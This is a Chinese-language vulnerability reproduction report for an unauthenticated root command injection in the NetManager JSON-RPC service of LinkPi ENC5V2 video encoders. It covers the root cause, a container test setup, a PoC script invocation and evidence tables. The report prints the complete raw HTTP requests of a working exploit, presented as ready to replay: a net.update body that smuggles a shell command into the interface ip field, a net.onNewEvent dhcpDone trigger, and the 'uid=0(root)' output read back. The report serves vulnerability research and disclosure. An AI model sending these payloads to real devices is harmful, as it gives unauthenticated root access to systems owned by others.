# VULN-netmanager-rpc-cmd-injection —— LinkPi ENC5V2 20260930 NetManager JSON-RPC 未认证命令注入（`/RPC2 net.update` + `net.onNewEvent dhcpDone` → `system()` 拼接，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5V2（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`）
- 组件：`/link/bin/NetManager`（JSON-RPC，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - nginx 把 `/RPC2` 反代到 127.0.0.1:6002 且无鉴权；NetManager 的 `net.update` 接受任意字段并让其成为当前网络状态。
  - `net.onNewEvent` 的 `dhcpDone` 事件触发时，NetManager 用 `system()` 把状态字段拼进 shell 命令（如对 gw 执行命令），未转义。
- 触发：未认证 `POST /RPC2 net.update` 写入带 `; <cmd> ;` 的 gw → `POST /RPC2 net.onNewEvent`（dhcpDone）→ root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 显示 gw=`nmk_206b3b`。
  - `net.onNewEvent(dhcpDone)` 返回 `{"result":null}`；`GET /config/nm_79c705d1.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（412 帧，sha256 `34c3d2fd1b2be077ca3866239d259f2b454aad1366b30ea7f940c967504e5f89`）、`poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 前置条件：NetManager 必须运行（真机 `init.sh` 第 16 行无条件拉起；`app.sh` 的 `default_programs` 也含它）。
- 本实验容器内：镜像只起 php-fpm/nginx，用 docker exec 手工启动 `. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1`；之后 `/RPC2` 反代到 127.0.0.1:6002。
- 不需要会话、Digest、任何 header/凭据；不需要设备重启。
- 不覆盖：其他 RPC 后端（`/RPC`→6001、`/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、`/RPC8`→7040、`/RPC9`→7050）；NetManager 其它方法（`net.getState`/`net.scanWifi`/`net.setSimpleWifi`/`net.update` 以外）未逐个审。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc5v2-20260930.zip`（192,652,310 字节，与 HTTP Content-Length 一致，
  来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc5v2-20260930.zip`）
  - zip sha256：`e3703a0de0e150d22e1f1ac64a58b4048c213b1401d0deb85817ef6a3b57772e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4261，392,816,600 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`0c950ae791054c721e85e395462d7b95e98814c62c10efb5f7f889eb5282e290`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`42cc5c55b5ada6c5f6b4f858c859d5cb1fbb618e5d8a7ed5c9201582858b9da7`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib64` 下 glibc 2.29；`/link/bin/NetManager`、`/link/bin/Monitor` 为 aarch64 ELF，
    not stripped），在 linux/arm64 容器里原生运行（仅 UPX 加壳的 nginx/php-fpm 走 qemu-user）。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCSHV2 / ENC4(HI3531DV200) 20260930 **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：`/link/shell` 与 ENCSHV2 20260930 只差 `cron.sh`（`ntpd` 参数 `-qNnd` 与开机
    `reboot` 段不同）与 `init/chip.sh`（芯片初始化）；`/usr/nginx/conf`、`/usr/php/etc` 逐字节一致；本固件另有 `link/shell/*.swp`。
  - 芯片/机型：`hardware.json` `fac=ENC5V2`、`model=ENC5V2`、`chip=SS528V100`、`interfaceV` 5 路 HDMI
    （`HDMI-1`..`HDMI-5`），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.mux=bspmm 0x010FF0048 0x0`、
    `gpio.index=201`；启用了 `portCtrl=false`、`button=false`，`function.ndi/srt/hls/intercom/remote=true`。
  - `/link/bin/Monitor` 存在且 `app.sh mk_mon_monitor()` 对 `SS528V100` 会返回 `sleep 3 && /link/bin/Monitor`
    （排除列表只有 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610）；nginx `/RPC6` → 127.0.0.1:7020。
- **镜像**：`linkpi-enc5v2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；`/link/bin/*` 等 aarch64 glibc 二进制原生运行；
    厂商 `usr/nginx/sbin/nginx` 与 `usr/php/sbin/php-fpm` 是 **UPX 3.94 加壳**的 aarch64 静态 ELF，
    在本机（Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，故用 `/qemu-aarch64-static`
    运行（与 ENC4 HI3531DV200 机型同一处理）；nginx 原路径放 3 行 shim 让 PHP 里的 in-guest exec 也走 qemu；
    厂商二进制本身未改。`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `$QEMU /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 / ENCSHV2 20260930 的差异**（迁移对照用）：
  1. 芯片 **SigmaStar SS528V100**（ENC1 为 HI3520DV400、ENCSHV2 为 SS524V100），本次为首个该芯片的 LinkPi 机型；
     二进制为 **aarch64**（/lib64 glibc 2.29），vendor daemon 为 SS528V100 对应构建（sha256 与友商机型不同）；
  2. `/link/webflex` 全部 PHP 与 ENC1 / ENCSHV2 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 存在：`RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象未登记，实测 `gpio.getState`
     → 502 且 daemon SIGSEGV），`JsonRPCServer::call` 空指针解引用路径仍在（符号 @ 0x33e60，解引用点 0x3405c）；
  5. `hardware.json` `gpio.type=sysfs`；5 路 HDMI 输入（非 SDI 机型）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5v2_20260930 linkpi-enc5v2:20260930
PORT=$(docker port linkpi_enc5v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc5v2_20260930 sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/nm_79c705d1.txt` | 404 | 153 |
| 30 | `POST /RPC2` | 200 | 58 |
| 45 | `POST /RPC2` | 200 | 3424 |
| 58 | `POST /RPC2` | 200 | 3424 |
| 72 | `POST /RPC2` | 200 | 3424 |
| 86 | `POST /RPC2` | 200 | 3424 |
| 100 | `POST /RPC2` | 200 | 3424 |
| 114 | `POST /RPC2` | 200 | 3424 |
| 128 | `POST /RPC2` | 200 | 3424 |
| 143 | `POST /RPC2` | 200 | 3424 |
| 157 | `POST /RPC2` | 200 | 3424 |
| 170 | `POST /RPC2` | 200 | 3424 |
| 184 | `POST /RPC2` | 200 | 3424 |
| 198 | `POST /RPC2` | 200 | 3424 |
| 212 | `POST /RPC2` | 200 | 3424 |
| 226 | `POST /RPC2` | 200 | 3424 |
| 240 | `POST /RPC2` | 200 | 3424 |
| 254 | `POST /RPC2` | 200 | 3424 |
| 268 | `POST /RPC2` | 200 | 3424 |
| 282 | `POST /RPC2` | 200 | 3424 |
| 297 | `POST /RPC2` | 200 | 3424 |
| 310 | `POST /RPC2` | 200 | 3424 |
| 324 | `POST /RPC2` | 200 | 3433 |
| 338 | `POST /RPC2` | 200 | 58 |
| 351 | `GET /config/nm_79c705d1.txt` | 200 | 51 |
| 364 | `POST /RPC2` | 200 | 58 |
| 378 | `POST /RPC2` | 200 | 3433 |
| 392 | `POST /RPC2` | 200 | 58 |
| 405 | `GET /config/nm_src_1a880508.txt` | 200 | 6750 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=cb72698170c750547a98081769ae5033; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_79c705d1.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_501280\", \"interface\": {\"nmk_501280\": {\"ip\": \"A; id > /link/config/nm_79c705d1.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_79c705d1.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_1a880508.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4a10e6d17f2d6ba76e47269b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  23: 0100007F:C41E 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        0 454390860 2 000000006d22f3b3 20 0 0 10 -1
  28: 050011AC:0050 0141A8C0:C4FC 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-netmanager-rpc-cmd-injection.pcap`：**412 帧**；sha256 `34c3d2fd1b2be077ca3866239d259f2b454aad1366b30ea7f940c967504e5f89`
- nonce：`RV-4a10e6d17f2d6ba76e47269b`（MANIFEST 同名；PCAP 原始字节出现 **30** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57765`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/nm_79c705d1.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `trigger: net.getState() shows the attacker state as current gw: gw='nmk_501280' (expected 'nmk_501280')` |
| PASS | `trigger: POST /RPC2 net.onNewEvent(dhcpDone) accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `readback: GET /config/nm_79c705d1.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 50428)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- NetManager 其余 RPC 方法。
- 其他 RPC 后端。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-netmanager-rpc-cmd-injection.md`
